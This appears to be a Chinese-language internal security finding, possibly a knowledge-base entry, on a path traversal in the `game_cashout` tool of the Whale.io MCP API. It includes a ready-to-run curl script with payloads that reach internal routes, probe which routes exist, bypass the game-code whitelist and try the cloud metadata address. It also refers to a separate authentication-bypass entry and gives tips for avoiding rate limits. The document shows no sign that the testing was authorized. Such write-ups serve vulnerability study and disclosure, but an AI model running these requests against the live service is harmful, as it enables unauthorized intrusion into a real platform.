# Whale.io MCP `game_cashout` round 参数路径穿越（内部 Originals 微服务路径注入 / 路由预言机）

- finding: task#68 / finding_id=685，severity medium，已实测（path-traversal）
- 入口：`POST https://api.playwhale.io/mcp`（JSON-RPC 2.0，MCP Streamable HTTP）

## 1. 原理

MCP 服务（serverInfo `whale-gameplay 1.0.0`）的 `game_cashout` 工具把用户可控的 `round`
字符串直接拼进内部 REST URL：

```
{内部base}/original-games/transaction/{gameCode}/cashout/{round}
```

拼接后的 URL 交给 WHATWG URL 解析器做归一化，`..`/`.` 段在真正发请求前就被消解。
于是 `round` 里的 `../` 可以：

1. 回退掉 `cashout`、`{gameCode}`、`transaction`、`original-games`，抵达内部服务根；
2. 指向任意内部 POST 路由（同 origin 内）。

内部服务的 404 文本 `Route POST:<path> not found` 被 MCP 层原样透传到工具返回值，
所以每个响应都是一次**路由存在性预言**：

| 回显 | 含义 |
|---|---|
| `Route POST:<path> not found` | 路径不存在，但 `<path>` 就是归一化后实际请求的路径（可直接读出来验证穿越） |
| `Service unavailable (500)` | 路由存在、执行中报错 |
| `Cashout failed: E2010` | 走到了 cashout 业务校验（round 格式非法） |
| `Cashout failed: E4002` | 走到了另一款游戏的结算校验（说明 gameCode 枚举被绕过） |

另外，工具 schema 把 `gameCode` 限定为 `whale_mines / whale_duck / whale_crock_dentist`，
而 round 的路径穿越可以指到 `whale_dice` 的 cashout 路由，绕过该枚举。

## 2. 前置条件

- 一个**已认证**的 MCP 会话：`Mcp-Session-Id: <uuid>`
  - 获取路径见知识库条目：`whale.io-mcp-邮箱-otp-认证绕过-hcaptcha-rest-auth-change-email-签发`
    （REST `/auth/change-email` 拿 hash + 6 位邮件码 → MCP `auth_verify_email_otp`）
- 会话有效的 HTTP 头要求：`Content-Type: application/json`，
  `Accept: application/json, text/event-stream`
- 直连出网：`curl --noproxy '*'`（本机系统代理会落到不同边缘，回显不一致）
- 请求间隔 ≥1s，避免 429

## 3. 复现

```bash
SID='<Mcp-Session-Id>'
MCP='https://api.playwhale.io/mcp'

call_cashout() {  # $1 = gameCode, $2 = round
  curl -s --noproxy '*' -X POST "$MCP" \
    -H 'Content-Type: application/json' \
    -H 'Accept: application/json, text/event-stream' \
    -H "Mcp-Session-Id: $SID" \
    --data-binary @- <<EOF
{"jsonrpc":"2.0","id":1,"method":"tools/call",
 "params":{"name":"game_cashout",
           "arguments":{"gameCode":"$1","round":"$2"}}}
EOF
}

# ① 基线：进入 cashout 业务逻辑
call_cashout whale_mines 'nonexistent123'
# → Cashout failed: E2010

# ② 穿越 3 级：改写内部路径
call_cashout whale_mines '../../../withdraw/request'
# → Cashout failed: Route POST:/original-games/withdraw/request not found

# ③ 穿越 4 级：抵达服务根
call_cashout whale_mines '../../../../admin'
# → Cashout failed: Route POST:/admin not found

# ④ 路由预言机：兄弟路由存在性（500 vs 404）
call_cashout whale_mines '../../whale_mines/bet'
# → Cashout failed: Service unavailable (500)   ← 路由存在

# ⑤ 绕过 gameCode 枚举，执行另一款游戏的结算逻辑
call_cashout whale_mines '../../whale_dice/cashout/nonexistent'
# → Cashout failed: E4002

# ⑥ 对照：主机不可切换
call_cashout whale_mines '//169.254.169.254/latest/meta-data/'
# → Cashout failed: Route POST:/original-games/transaction/whale_mines/cashout///169.254.169.254/latest/meta-data/ not found
```

## 4. 判据

- **穿越成立**：回显里的 `Route POST:<path>` 与拼接公式归一化后的路径一致，且 `../` 段消失；
  调整 `../` 层数即可控制到达的路径 —— 这是最直接的证明。
- **路径可控**：`../../../../admin` 得到 `/admin`，说明已到内部服务根。
- **路由存在性**：同一路径族里 404 ↔ 500 的切换即存在/不存在之分（⑤ 里的 `bet` 为 500）。
- **枚举绕过**：返回另一款游戏的业务错误码（E4002 ≠ E2010）即证明 gameCode 白名单被绕。

## 5. 已证否 / 局限（不要重复尝试）

- **不能切主机**：`//169.254.169.254/...`、`http://127.0.0.1/...` 都被当作普通路径拼在
  `/original-games/transaction/{game}/cashout/` 之后，回显仍是 404 且路径中带 `///`。
  说明内部调用是「固定 base + 路径字符串拼接 + 归一化」，不是可被协议相对 URL 覆盖的 URL 拼接。
- **内部服务路由面很小**：实测只暴露 `/{game}/bet` 与 `/{game}/cashout` 两个 POST 路由，
  爬到根之后也没有找到可用的管理/提现入口。
- **未取到凭据、未改动余额**，不构成直接资金面利用；价值在于内部路由枚举与 gameCode 枚举绕过。

## 6. 常见失败原因

- `401 / JSON-RPC error`：`Mcp-Session-Id` 缺失或会话过期，需重新走 OTP 认证拿会话。
- `406`：缺 `Accept: application/json, text/event-stream`。
- 回显变成 HTML/JSON 网关错误：被本地系统代理或 CDN 边缘接管 → 加 `--noproxy '*'`。
- 始终返回 E2010：round 没有触发拼接（确认 `../` 层级足够，或 gameCode 不在允许列表内被前置拦截）。
